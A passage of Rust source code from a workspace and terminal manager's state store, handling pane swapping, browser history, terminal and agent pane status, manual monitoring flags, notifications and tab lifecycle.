                .ok_or_else(|| format!("No pane found for {source_pane_id}"))?;
            let target_location = find_pane_location(&snapshot.workspaces, target_pane_id)
                .ok_or_else(|| format!("No pane found for {target_pane_id}"))?;

            if source_location != target_location {
                return Err(
                    "Pane swapping is currently limited to the same workspace surface".into(),
                );
            }

            let (workspace_index, surface_index) = source_location;
            let workspace = snapshot
                .workspaces
                .get_mut(workspace_index)
                .ok_or_else(|| "Workspace disappeared while swapping panes".to_string())?;
            let surface = workspace
                .surfaces
                .get_mut(surface_index)
                .ok_or_else(|| "Surface disappeared while swapping panes".to_string())?;

            let source_node = clone_pane_node(&surface.root, source_pane_id)
                .ok_or_else(|| format!("Failed to clone source pane {source_pane_id}"))?;
            let target_node = clone_pane_node(&surface.root, target_pane_id)
                .ok_or_else(|| format!("Failed to clone target pane {target_pane_id}"))?;
            let temp_pane_id = PaneId(next_id("pane-swap-temp"));
            let temp_source_node = with_pane_id(source_node.clone(), temp_pane_id.clone());

            if !replace_pane_node(&mut surface.root, source_pane_id, temp_source_node) {
                return Err(format!("Failed to replace source pane {source_pane_id}"));
            }

            if !replace_pane_node(&mut surface.root, target_pane_id, source_node.clone()) {
                return Err(format!("Failed to replace target pane {target_pane_id}"));
            }

            if !replace_pane_node(&mut surface.root, &temp_pane_id.0, target_node.clone()) {
                return Err(format!(
                    "Failed to replace temporary pane {}",
                    temp_pane_id.0
                ));
            }

            if surface.active_pane_id.0 == source_pane_id {
                surface.active_pane_id = pane_id_from_node(&target_node);
            } else if surface.active_pane_id.0 == target_pane_id {
                surface.active_pane_id = pane_id_from_node(&source_node);
            }

            snapshot.active_workspace_id = workspace.workspace_id.clone();
            Ok(())
        })
    }

    pub fn update_browser_url(&self, browser_id: &str, url: String) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let browser = snapshot
            .browser_sessions
            .iter_mut()
            .find(|browser| browser.browser_id.0 == browser_id)
            .ok_or_else(|| format!("No browser session found for {browser_id}"))?;

        let normalized = normalize_url(&url);
        if browser.history_index + 1 < browser.history.len() {
            browser.history.truncate(browser.history_index + 1);
        }
        browser.history.push(normalized.clone());
        browser.history_index = browser.history.len() - 1;
        browser.current_url = Some(normalized);
        browser.is_loading = true;
        browser.last_error = None;
        Ok(())
    }

    /// Mark a browser session as agent-backed so the pane connects to the
    /// agent's existing stream instead of starting its own daemon.
    pub fn set_browser_agent_session_name(&self, browser_id: &BrowserId, session_name: String) {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(browser) = snapshot
            .browser_sessions
            .iter_mut()
            .find(|b| b.browser_id == *browser_id)
        {
            browser.agent_session_name = Some(session_name);
        }
    }

    pub fn browser_history_step(&self, browser_id: &str, step: isize) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let browser = snapshot
            .browser_sessions
            .iter_mut()
            .find(|browser| browser.browser_id.0 == browser_id)
            .ok_or_else(|| format!("No browser session found for {browser_id}"))?;

        if browser.history.is_empty() {
            return Ok(());
        }

        let current = browser.history_index as isize;
        let next = (current + step).clamp(0, browser.history.len() as isize - 1) as usize;
        browser.history_index = next;
        browser.current_url = browser.history.get(next).cloned();
        browser.is_loading = true;
        browser.last_error = None;
        Ok(())
    }

    pub fn reload_browser(&self, browser_id: &str) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let browser = snapshot
            .browser_sessions
            .iter_mut()
            .find(|browser| browser.browser_id.0 == browser_id)
            .ok_or_else(|| format!("No browser session found for {browser_id}"))?;
        browser.is_loading = true;
        browser.last_error = None;
        Ok(())
    }

    pub fn set_browser_loading_state(
        &self,
        browser_id: &str,
        is_loading: bool,
        error: Option<String>,
    ) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let browser = snapshot
            .browser_sessions
            .iter_mut()
            .find(|browser| browser.browser_id.0 == browser_id)
            .ok_or_else(|| format!("No browser session found for {browser_id}"))?;
        browser.is_loading = is_loading;
        browser.last_error = error;
        Ok(())
    }

    pub fn update_terminal_session_shell(&self, session: &str, shell: String, uses_daemon: bool) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(terminal) = snapshot
            .terminal_sessions
            .iter_mut()
            .find(|terminal| terminal.session_id.0 == session)
        {
            terminal.shell = Some(shell);
            terminal.daemon_unused &= !uses_daemon;
            return true;
        }
        false
    }

    pub fn update_terminal_session_command(&self, session: &str, command: String) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(terminal) = snapshot
            .terminal_sessions
            .iter_mut()
            .find(|terminal| terminal.session_id.0 == session)
        {
            terminal.original_command = Some(command);
            return true;
        }
        false
    }

    /// Store an adapter capture key-value pair on a terminal session.
    /// Called immediately when hooks fire so each pane owns its own data.
    /// Returns whether the capture actually moved, so callers can emit only on
    /// change — the hook endpoint re-sends the same session id on every event.
    pub fn set_terminal_adapter_capture(&self, session: &str, key: &str, value: &str) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(terminal) = snapshot
            .terminal_sessions
            .iter_mut()
            .find(|terminal| terminal.session_id.0 == session)
        {
            let previous = terminal
                .adapter_captures
                .insert(key.to_string(), value.to_string());
            return previous.as_deref() != Some(value);
        }
        false
    }

    /// Get all adapter captures for a terminal session.
    pub fn get_terminal_adapter_captures(&self, session: &str) -> std::collections::HashMap<String, String> {
        let snapshot = self.inner.lock().unwrap();
        snapshot
            .terminal_sessions
            .iter()
            .find(|terminal| terminal.session_id.0 == session)
            .map(|t| t.adapter_captures.clone())
            .unwrap_or_default()
    }

    /// Clear all adapter captures for a terminal session (e.g. when user clicks "Start fresh").
    /// Returns whether anything was actually cleared.
    pub fn clear_terminal_adapter_captures(&self, session: &str) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(terminal) = snapshot
            .terminal_sessions
            .iter_mut()
            .find(|terminal| terminal.session_id.0 == session)
        {
            if terminal.adapter_captures.is_empty() {
                return false;
            }
            terminal.adapter_captures.clear();
            return true;
        }
        false
    }

    pub fn update_terminal_session_size(&self, session: &str, cols: u16, rows: u16) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(terminal) = snapshot
            .terminal_sessions
            .iter_mut()
            .find(|terminal| terminal.session_id.0 == session)
        {
            terminal.cols = cols;
            terminal.rows = rows;
            return true;
        }
        false
    }

    /// Returns whether anything actually moved, so the caller can emit only on
    /// change — a repeated status for an unchanged session is not news.
    pub fn update_terminal_session_status(
        &self,
        session: &str,
        state: TerminalSessionState,
        message: Option<String>,
        exit_code: Option<u32>,
    ) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        if let Some(terminal) = snapshot
            .terminal_sessions
            .iter_mut()
            .find(|terminal| terminal.session_id.0 == session)
        {
            let changed = terminal.state != state
                || terminal.last_message != message
                || terminal.exit_code != exit_code;
            terminal.state = state;
            terminal.last_message = message;
            terminal.exit_code = exit_code;
            return changed;
        }
        false
    }

    /// Set agent status for a pane. Idle removes the entry.
    ///
    /// A non-idle status is the one trustworthy "an agent is doing
    /// something here" signal the backend sees, so it doubles as the
    /// activity stamp the idle sweep reads. Idle is deliberately not
    /// stamped — going quiet is the absence of work, not work.
    pub fn set_pane_status(&self, pane_id: &str, status: PaneStatus) {
        let mut snapshot = self.inner.lock().unwrap();
        if status == PaneStatus::Idle {
            snapshot.pane_statuses.remove(pane_id);
        } else {
            snapshot.pane_statuses.insert(pane_id.to_string(), status);
            if let Some(workspace_id) = find_workspace_id_for_pane(&snapshot.workspaces, pane_id) {
                stamp_workspace_activity(&mut snapshot, &workspace_id);
            }
        }
    }

    /// Resolve session_id to pane_id and set status. Returns true if found.
    pub fn set_pane_status_by_session(&self, session_id: &str, status: PaneStatus) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        // The owning workspace is captured alongside the pane during the
        // same walk — the tree has already been searched, and re-finding
        // the workspace by pane id afterwards would just walk it twice.
        let resolved = snapshot.workspaces.iter().find_map(|ws| {
            ws.surfaces
                .iter()
                .find_map(|s| find_terminal_pane_id(&s.root, session_id))
                .map(|pane_id| (ws.workspace_id.clone(), pane_id))
        });
        if let Some((workspace_id, pane_id)) = resolved {
            if status == PaneStatus::Idle {
                snapshot.pane_statuses.remove(&pane_id.0);
            } else {
                snapshot.pane_statuses.insert(pane_id.0, status);
                stamp_workspace_activity(&mut snapshot, &workspace_id);
            }
            true
        } else {
            false
        }
    }

    /// Resolve a chat `thread_id` to its `AgentChat` pane and update the
    /// pane status, the chat-pane analogue of
    /// [`set_pane_status_by_session`]. The terminal resolver deliberately
    /// skips `AgentChat` nodes (chat panes carry a `thread_id`, not a PTY
    /// `session_id`), so chat sessions need their own thread→pane walk to
    /// publish into the shared `pane_statuses` store the sidebar reads.
    ///
    /// Returns `true` only when the stored status actually changed, so the
    /// high-frequency `content_delta` token stream can skip a redundant
    /// frontend emit once the pane is already `Working`. `Idle` removes the
    /// entry, mirroring the session-keyed variant.
    pub fn set_pane_status_by_thread(&self, thread_id: &str, status: PaneStatus) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let resolved = snapshot.workspaces.iter().find_map(|ws| {
            ws.surfaces
                .iter()
                .find_map(|s| find_agent_chat_pane_id(&s.root, thread_id))
                .map(|pane_id| (ws.workspace_id.clone(), pane_id))
        });
        let Some((workspace_id, pane_id)) = resolved else {
            return false;
        };
        if status == PaneStatus::Idle {
            return snapshot.pane_statuses.remove(&pane_id.0).is_some();
        }
        if snapshot.pane_statuses.get(&pane_id.0) == Some(&status) {
            return false;
        }
        snapshot.pane_statuses.insert(pane_id.0, status);
        // Stamped below the change-guard on purpose: the `content_delta`
        // stream re-asserts `Working` for every token, and re-stamping on
        // each one would be a write per token for no added fidelity.
        stamp_workspace_activity(&mut snapshot, &workspace_id);
        true
    }

    /// Resolve a chat `thread_id` to the id of the `AgentChat` pane it is
    /// bound to, walking every workspace surface. Returns `None` when no
    /// pane currently carries the thread (e.g. the pane was closed). Used
    /// by the backend auto-resume path to rebuild the workspace env
    /// overlay for a session it is silently restarting.
    pub fn agent_chat_pane_id_for_thread(&self, thread_id: &str) -> Option<String> {
        let snapshot = self.inner.lock().unwrap();
        snapshot.workspaces.iter().find_map(|ws| {
            ws.surfaces
                .iter()
                .find_map(|s| find_agent_chat_pane_id(&s.root, thread_id))
                .map(|pane_id| pane_id.0)
        })
    }

    /// Whether the `AgentChat` pane bound to `thread_id` currently lives in
    /// the active workspace. Mirrors `hooks.rs`'s `is_pane_active_for_session`
    /// so a chat turn that finishes in the workspace the user is already
    /// looking at clears to `Idle` instead of raising a review dot.
    pub fn is_thread_pane_in_active_workspace(&self, thread_id: &str) -> bool {
        let snapshot = self.inner.lock().unwrap();
        snapshot.workspaces.iter().any(|ws| {
            ws.workspace_id == snapshot.active_workspace_id
                && ws
                    .surfaces
                    .iter()
                    .any(|s| find_agent_chat_pane_id(&s.root, thread_id).is_some())
        })
    }

    /// Where an agent notification for a terminal session should lead.
    pub fn notification_target_for_session(&self, session_id: &str) -> Option<NotificationTarget> {
        self.notification_target(|root| find_terminal_pane_id(root, session_id))
    }

    /// Where an agent notification for a chat thread should lead.
    pub fn notification_target_for_thread(&self, thread_id: &str) -> Option<NotificationTarget> {
        self.notification_target(|root| find_agent_chat_pane_id(root, thread_id))
    }

    fn notification_target(
        &self,
        find_pane: impl Fn(&PaneNodeSnapshot) -> Option<PaneId>,
    ) -> Option<NotificationTarget> {
        let snapshot = self.inner.lock().unwrap();
        snapshot.workspaces.iter().find_map(|ws| {
            let pane_id = ws.surfaces.iter().find_map(|s| find_pane(&s.root))?;
            Some(NotificationTarget {
                workspace_id: ws.workspace_id.0.clone(),
                workspace_title: ws.title.clone(),
                pane_id: pane_id.0,
                muted: ws.notifications_muted,
                in_active_workspace: ws.workspace_id == snapshot.active_workspace_id,
            })
        })
    }

    /// Clear working/permission status for a session (on terminal exit).
    pub fn clear_transient_pane_status_by_session(&self, session_id: &str) {
        let mut snapshot = self.inner.lock().unwrap();
        clear_transient_pane_status(&mut snapshot, session_id);
    }

    /// Delta-returning variant of
    /// [`Self::clear_transient_pane_status_by_session`]. Only the two callers
    /// whose whole operation is this one clear use it — the rest of the
    /// pane-status writers mutate other domains in the same breath and stay on
    /// full snapshot emits.
    pub fn clear_transient_pane_status_by_session_delta(
        &self,
        session_id: &str,
    ) -> Option<RevisionedDelta> {
        self.mutate_with_delta(|snapshot| {
            let pane_id = clear_transient_pane_status(snapshot, session_id)?;
            // The delta bypasses `apply_manual_monitors` (it ships one map
            // entry, not a snapshot), so the combination has to be repeated
            // here — otherwise a terminal agent that ran `codemux monitor
            // start` and then went quiet would have its badge cleared by the
            // stuck-status sweep instead of settling to Monitoring.
            let status = snapshot
                .manual_monitors
                .contains_key(&pane_id)
                .then_some(PaneStatus::Monitoring);
            Some(AppStateDelta::PaneStatus { pane_id, status })
        })
    }

    /// Flag `pane_id` as monitoring on behalf of whatever agent owns it, with
    /// an optional human reason. Returns `false` when nothing changed.
    ///
    /// The provider-agnostic entry point behind `codemux monitor start` and the
    /// `monitor_start` socket command. Deliberately does not care whether the
    /// pane is a terminal, a chat pane, or which provider drives it — the whole
    /// point is that an agent Codemux has no event stream for can still say
    /// "I'm still watching this".
    pub fn start_manual_monitor(&self, pane_id: &str, reason: Option<String>) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let previous = snapshot
            .manual_monitors
            .insert(pane_id.to_string(), reason.clone());
        // A monitoring agent is doing real (if quiet) work, so it stamps the
        // workspace exactly like any other non-idle status — a babysat
        // workspace must not look stale to the idle sweep.
        if let Some(workspace_id) = find_workspace_id_for_pane(&snapshot.workspaces, pane_id) {
            stamp_workspace_activity(&mut snapshot, &workspace_id);
        }
        previous.map(|prev| prev != reason).unwrap_or(true)
    }

    /// Clear `pane_id`'s manual monitoring flag. Returns `false` when it was
    /// not set, so callers can skip a redundant emit. Idempotent.
    pub fn stop_manual_monitor(&self, pane_id: &str) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        snapshot.manual_monitors.remove(pane_id).is_some()
    }

    /// `Some(reason)` when `pane_id` carries a manual monitoring flag (the
    /// inner `Option` is the reason, absent when none was given), `None` when
    /// it does not. Two levels of `Option` on purpose: "not monitoring" and
    /// "monitoring, no reason given" are different answers.
    #[allow(clippy::option_option)]
    pub fn manual_monitor_reason(&self, pane_id: &str) -> Option<Option<String>> {
        self.inner.lock().unwrap().manual_monitors.get(pane_id).cloned()
    }

    /// Resolve the pane a `monitor_start` / `monitor_stop` should target.
    ///
    /// Kept deliberately dumb, because the callers are agents reading their own
    /// injected environment rather than users pointing at things:
    /// 1. an explicit `pane_id` that exists wins outright;
    /// 2. otherwise the named workspace (or the active one) hands back its
    ///    active surface's active pane — the pane the agent is almost
    ///    certainly running in;
    /// 3. failing that, the workspace's first pane in tree order.
    ///
    /// `None` when nothing resolves at all (unknown ids, no open workspace).
    pub fn resolve_monitor_pane(
        &self,
        pane_id: Option<&str>,
        workspace_id: Option<&str>,
    ) -> Option<String> {
        let snapshot = self.inner.lock().unwrap();
        if let Some(pane_id) = pane_id.filter(|id| !id.is_empty()) {
            if find_workspace_id_for_pane(&snapshot.workspaces, pane_id).is_some() {
                return Some(pane_id.to_string());
            }
        }
        let target = workspace_id
            .filter(|id| !id.is_empty())
            .map(|id| id.to_string())
            .unwrap_or_else(|| snapshot.active_workspace_id.0.clone());
        let workspace = snapshot
            .workspaces
            .iter()
            .find(|ws| ws.workspace_id.0 == target)?;
        let active = workspace
            .surfaces
            .iter()
            .find(|s| s.surface_id == workspace.active_surface_id)
            .map(|s| s.active_pane_id.0.clone());
        active.or_else(|| {
            workspace
                .surfaces
                .iter()
                .flat_map(|s| collect_pane_ids_from_node(&s.root))
                .next()
        })
    }

    /// Forget every manual monitoring flag for the panes in `pane_ids`.
    /// Called when panes/workspaces close: a flag outliving its pane would
    /// keep a dead pane id in the map forever and, worse, resurrect the badge
    /// if the id were ever reused.
    pub fn clear_manual_monitors_for_panes(&self, pane_ids: &[String]) {
        if pane_ids.is_empty() {
            return;
        }
        let mut snapshot = self.inner.lock().unwrap();
        for pane_id in pane_ids {
            snapshot.manual_monitors.remove(pane_id);
        }
    }

    pub fn add_notification(
        &self,
        session_id: Option<String>,
        pane_id: Option<String>,
        message: String,
        level: NotificationLevel,
    ) -> Result<String, String> {
        let mut snapshot = self.inner.lock().unwrap();

        let workspace_id = if let Some(session_id) = &session_id {
            find_workspace_id_for_session(&snapshot.workspaces, session_id)
                .ok_or_else(|| format!("No workspace found for session {session_id}"))?
        } else if let Some(pane_id) = &pane_id {
            find_workspace_id_for_pane(&snapshot.workspaces, pane_id)
                .ok_or_else(|| format!("No workspace found for pane {pane_id}"))?
        } else {
            snapshot.active_workspace_id.clone()
        };
        let is_active_workspace = workspace_id == snapshot.active_workspace_id;

        let notification_id = next_id("notification");
        snapshot.notifications.push(NotificationSnapshot {
            notification_id: notification_id.clone(),
            workspace_id: workspace_id.clone(),
            pane_id: pane_id.map(PaneId),
            session_id: session_id.map(SessionId),
            level,
            message: message.clone(),
            read: is_active_workspace,
            created_at_ms: current_time_ms(),
        });
        let count = snapshot.notifications.len();
        if count > MAX_NOTIFICATIONS {
            snapshot.notifications.drain(..count - MAX_NOTIFICATIONS);
        }

        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id == workspace_id)
        {
            workspace.notification_count += 1;
            workspace.latest_agent_state = Some(message);
        }

        Ok(notification_id)
    }

    // ---- Tab management ----

    pub fn create_tab(
        &self,
        workspace_id: &str,
        kind: TabKind,
    ) -> Result<(String, Option<SessionId>), String> {
        self.create_tab_with_selection(workspace_id, kind, true)
    }

    pub fn create_tab_with_selection(
        &self,
        workspace_id: &str,
        kind: TabKind,
        select: bool,
    ) -> Result<(String, Option<SessionId>), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let workspace = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No workspace found for {workspace_id}"))?;
        self.check_terminal_creation(&workspace.workspace_id, None)?;

        let tab_id = next_id("tab");
        let mut new_session_id: Option<SessionId> = None;

        match kind {
            TabKind::Terminal => {
                let title = next_terminal_tab_title(&workspace.tabs);
                let surface_id = SurfaceId(next_id("surface"));
                let pane_id = PaneId(next_id("pane"));
                let session_id = SessionId(next_id("session"));
                let cwd = workspace.cwd.clone();
                let shell = if workspace.host_id.is_some() {
                    Some("bash".to_string())
                } else {
                    env::var("SHELL").ok()
                };

                workspace.surfaces.push(SurfaceSnapshot {
                    surface_id: surface_id.clone(),
                    title: "Surface".into(),
                    active_pane_id: pane_id.clone(),
                    root: PaneNodeSnapshot::Terminal {
                        pane_id,
                        session_id: session_id.clone(),
                        title: "Terminal".into(),
                    },
                });

                snapshot.terminal_sessions.push(TerminalSessionSnapshot {
                    session_id: session_id.clone(),
                    daemon_unused: true,
                    restore_predecessor_session_id: None,
                    title: "Terminal".into(),
                    shell,
                    cwd,
                    cols: 80,
                    rows: 24,
                    state: TerminalSessionState::Starting,
                    last_message: None,
                    exit_code: None,
                    original_command: None,
                    adapter_captures: Default::default(),
                });

                new_session_id = Some(session_id);

                // Re-borrow workspace after snapshot mutation
                let workspace = snapshot
                    .workspaces
                    .iter_mut()
                    .find(|w| w.workspace_id.0 == workspace_id)
                    .unwrap();

                workspace.tabs.push(TabSnapshot {
                    tab_id: tab_id.clone(),
                    kind: TabKind::Terminal,
                    title,
                    surface_id: Some(surface_id.clone()),
                    browser_id: None,
                    icon: None,
                });
                if select || workspace.active_tab_id.is_empty() {
                    workspace.active_tab_id = tab_id.clone();
                    workspace.active_surface_id = surface_id;
                }

                return Ok((tab_id, new_session_id));
            }
            TabKind::Browser => {
                let browser_id = BrowserId(next_id("browser"));
                snapshot.browser_sessions.push(BrowserSessionSnapshot {
                    browser_id: browser_id.clone(),
                    title: "Browser".into(),
                    current_url: Some(DEFAULT_BROWSER_URL.into()),
                    history: vec![DEFAULT_BROWSER_URL.into()],
                    history_index: 0,
                    is_loading: false,
                    last_error: None,
                    agent_session_name: None,
                });

                let workspace = snapshot
                    .workspaces
                    .iter_mut()
                    .find(|w| w.workspace_id.0 == workspace_id)
                    .unwrap();

                workspace.tabs.push(TabSnapshot {
                    tab_id: tab_id.clone(),
                    kind: TabKind::Browser,
                    title: "Browser".into(),
                    surface_id: None,
                    browser_id: Some(browser_id),
                    icon: None,
                });
                if select || workspace.active_tab_id.is_empty() {
                    workspace.active_tab_id = tab_id.clone();
                }
            }
            TabKind::Diff => {
                workspace.tabs.push(TabSnapshot {
                    tab_id: tab_id.clone(),
                    kind: TabKind::Diff,
                    title: "Changes".into(),
                    surface_id: None,
                    browser_id: None,
                    icon: None,
                });
                if select || workspace.active_tab_id.is_empty() {
                    workspace.active_tab_id = tab_id.clone();
                }
            }
            TabKind::Editor => {
                workspace.tabs.push(TabSnapshot {
                    tab_id: tab_id.clone(),
                    kind: TabKind::Editor,
                    title: "Editor".into(),
                    surface_id: None,
                    browser_id: None,
                    icon: None,
                });
                if select || workspace.active_tab_id.is_empty() {
                    workspace.active_tab_id = tab_id.clone();
                }
            }
        }

        Ok((tab_id, new_session_id))
    }

    pub fn close_tab(&self, workspace_id: &str, tab_id: &str) -> Result<CloseTabResult, String> {
        self.close_tab_with_precommit(workspace_id, tab_id, |_, _| Ok(()))
            .map(|(result, ())| result)
    }

    pub(crate) fn close_tab_with_precommit<T>(
        &self,
        workspace_id: &str,
        tab_id: &str,
        precommit: impl FnOnce(&str, &[SessionId]) -> Result<T, String>,
    ) -> Result<(CloseTabResult, T), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let workspace = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No workspace found for {workspace_id}"))?;

        let tab_index = workspace
            .tabs
            .iter()
            .position(|t| t.tab_id == tab_id)
            .ok_or_else(|| format!("No tab found for {tab_id}"))?;

        let tab = &workspace.tabs[tab_index];

        // Collect resources to clean up
        let mut removed_sessions: Vec<SessionId> = vec![];
        let mut removed_browser_ids: Vec<BrowserId> = vec![];
        let mut removed_agent_chat_threads: Vec<(crate::agent_provider::ProviderKind, String)> =
            vec![];

        // Tab-level browser ID (for dedicated browser tabs)
        if let Some(ref bid) = tab.browser_id {
            removed_browser_ids.push(bid.clone());
        }

        // If terminal tab, remove its surface and collect session + browser IDs
        // from the pane tree (browser panes are embedded in splits, not on the tab).
        let surface_index = tab.surface_id.as_ref().and_then(|surface_id| {
            workspace.surfaces.iter().position(|surface| surface.surface_id == *surface_id)
        });
        if let Some(index) = surface_index {
            let surface = &workspace.surfaces[index];
            collect_session_ids_from_tree(&surface.root, &mut removed_sessions);
            collect_browser_ids_from_tree(&surface.root, &mut removed_browser_ids);
            collect_agent_chat_threads_from_tree(&surface.root, &mut removed_agent_chat_threads);
        }

        let prepared = precommit(workspace_id, &removed_sessions)?;
        workspace.tabs.remove(tab_index);
        if let Some(index) = surface_index {
            workspace.surfaces.remove(index);
        }

        // If closed tab was active, activate adjacent tab (or clear if no tabs left)
        if workspace.active_tab_id == tab_id {
            if workspace.tabs.is_empty() {
                workspace.active_tab_id = String::new();
                workspace.active_surface_id = SurfaceId(String::new());
            } else {
                // Select the next tab — after the removal it slid into
                // tab_index — falling back to the previous tab when the closed
                // tab was last. Mirrors active_id_after_removal and standard
                // editor/browser tab behavior (was: always the previous tab).
                let new_index = if tab_index < workspace.tabs.len() {
                    tab_index
                } else {
                    tab_index - 1
                };
                let new_tab = &workspace.tabs[new_index];
                workspace.active_tab_id = new_tab.tab_id.clone();
                if let Some(ref sid) = new_tab.surface_id {
                    workspace.active_surface_id = sid.clone();
                }
            }
        }

        // Remove terminal sessions from snapshot
        for session_id in &removed_sessions {
            snapshot
                .terminal_sessions
                .retain(|s| s.session_id != *session_id);
        }

        // Remove browser sessions from snapshot
        for browser_id in &removed_browser_ids {
            snapshot
                .browser_sessions
                .retain(|b| b.browser_id != *browser_id);
        }

        Ok((CloseTabResult {
            removed_sessions,
            removed_browser_ids,
            removed_agent_chat_threads,
        }, prepared))
    }

    pub fn activate_tab(&self, workspace_id: &str, tab_id: &str) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let workspace = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No workspace found for {workspace_id}"))?;

        let tab = workspace
            .tabs
            .iter()
            .find(|t| t.tab_id == tab_id)
            .ok_or_else(|| format!("No tab found for {tab_id}"))?;

        workspace.active_tab_id = tab_id.to_string();
        if let Some(ref surface_id) = tab.surface_id {
            workspace.active_surface_id = surface_id.clone();

            // Clear "review" pane statuses for panes in this tab only
            if let Some(surface) = workspace
                .surfaces
                .iter()
                .find(|s| s.surface_id == *surface_id)
            {
                let pane_ids = collect_pane_ids_from_node(&surface.root);
                for pid in pane_ids {
                    if snapshot.pane_statuses.get(&pid) == Some(&PaneStatus::Review) {
                        snapshot.pane_statuses.remove(&pid);
                    }
                }
            }
        }
        Ok(())
    }

    pub fn rename_tab(
        &self,
        workspace_id: &str,
        tab_id: &str,
        title: String,
    ) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let workspace = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No workspace found for {workspace_id}"))?;

        let tab = workspace
            .tabs
            .iter_mut()
            .find(|t| t.tab_id == tab_id)
            .ok_or_else(|| format!("No tab found for {tab_id}"))?;

        tab.title = title;
        Ok(())
    }

    pub fn set_tab_icon(
        &self,
        workspace_id: &str,
        tab_id: &str,
        icon: Option<String>,
    ) -> Result<(), String> {
        let mut snapshot = self.inner.lock().unwrap();
        let workspace = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
            .ok_or_else(|| format!("No workspace found for {workspace_id}"))?;

        let tab = workspace
            .tabs
            .iter_mut()
            .find(|t| t.tab_id == tab_id)
            .ok_or_else(|| format!("No tab found for {tab_id}"))?;

        tab.icon = icon;
        Ok(())
    }

    /// Migrate workspaces loaded from disk that predate the tab system.
    /// Only applies to workspaces that have surfaces but no tabs (old format).
    /// Workspaces with 0 surfaces AND 0 tabs are intentionally empty.
    pub fn migrate_tabs_if_needed(&self) {
        let mut snapshot = self.inner.lock().unwrap();
        for workspace in &mut snapshot.workspaces {
            workspace.migrate_legacy_tab();
        }
    }

    /// Re-resolve project_root for all workspaces using find_git_root().
    /// Fixes old workspaces created before worktree-aware project detection.
    pub fn migrate_project_roots(&self) {
        let mut snapshot = self.inner.lock().unwrap();
        for workspace in &mut snapshot.workspaces {
            let path_str = workspace
                .project_root
                .as_deref()
                .unwrap_or(&workspace.cwd);
            let path = std::path::Path::new(path_str);
            if let Some(resolved) = crate::config::workspace_config::find_git_root(path) {
                let resolved_str = resolved.display().to_string();
                let current = workspace.project_root.as_deref().unwrap_or("");
                if resolved_str != current {
                    eprintln!(
                        "[migrate] project_root updated for {}: {} -> {}",
                        workspace.workspace_id.0, current, resolved_str
                    );
                    workspace.project_root = Some(resolved_str);
                }
            }
        }
    }

    /// Every agent-browser CLI session name that could belong to a live
    /// workspace: the stable cwd-derived name for every workspace, plus the
    /// `cli_session_name` of every tracked `agent_browser_sessions` entry.
    /// Consumed by the periodic orphan sweep (issue #126) — a tracked
    /// session survives the sweep as long as its name shows up here.
    pub fn live_agent_browser_session_names(&self) -> std::collections::HashSet<String> {
        let snapshot = self.inner.lock().unwrap();
        let mut names = std::collections::HashSet::new();
        for w in &snapshot.workspaces {
            names.insert(stable_browser_session_name(&w.cwd));
        }
        for s in &snapshot.agent_browser_sessions {
            names.insert(s.cli_session_name.clone());
        }
        names
    }
}

pub struct CloseTabResult {
    pub removed_sessions: Vec<SessionId>,
    pub removed_browser_ids: Vec<BrowserId>,
    pub removed_agent_chat_threads: Vec<(crate::agent_provider::ProviderKind, String)>,
}

/// Return value of `AppStateStore::close_workspace`. Carries both the fallback
/// workspace id the UI should activate next and the list of terminal sessions
/// whose PTY children the command layer still needs to kill.
///
/// Returning the session ids from the same lock acquisition that removes the
/// workspace closes the TOCTOU race a command-level snapshot would leave:
/// if a new pane were created between a pre-close snapshot and the state
/// mutation, the snapshotted id list would miss it and the PTY would leak.
pub struct CloseWorkspaceResult {
    pub fallback: WorkspaceId,
    pub removed_sessions: Vec<SessionId>,
    pub removed_agent_chat_threads: Vec<(crate::agent_provider::ProviderKind, String)>,
    /// `cli_session_name`s of the agent-browser sessions removed alongside
    /// this workspace (issue #126). Collected under the same lock
    /// acquisition that removes the workspace, so there is no TOCTOU race
    /// with a concurrent agent-browser session creation for this
    /// workspace: a session created after this snapshot simply won't
    /// belong to the (now-gone) workspace, and one created before it is
    /// guaranteed to be caught here rather than leaking as an orphaned
    /// daemon.
    pub removed_agent_browser_sessions: Vec<String>,
}

fn collect_session_ids_from_tree(node: &PaneNodeSnapshot, out: &mut Vec<SessionId>) {
    match node {
        PaneNodeSnapshot::Terminal { session_id, .. } => out.push(session_id.clone()),
        PaneNodeSnapshot::Browser { .. } | PaneNodeSnapshot::AgentChat { .. } => {}
        PaneNodeSnapshot::Split { children, .. } => {
            for child in children {
                collect_session_ids_from_tree(child, out);
            }
        }
    }
}

fn collect_agent_chat_threads_from_tree(
    node: &PaneNodeSnapshot,
    out: &mut Vec<(crate::agent_provider::ProviderKind, String)>,
) {
    match node {
        PaneNodeSnapshot::AgentChat {
            thread_id: Some(thread),
            provider: Some(kind),
            ..
        } => out.push((*kind, thread.clone())),
        PaneNodeSnapshot::AgentChat { .. }
        | PaneNodeSnapshot::Terminal { .. }
        | PaneNodeSnapshot::Browser { .. } => {}
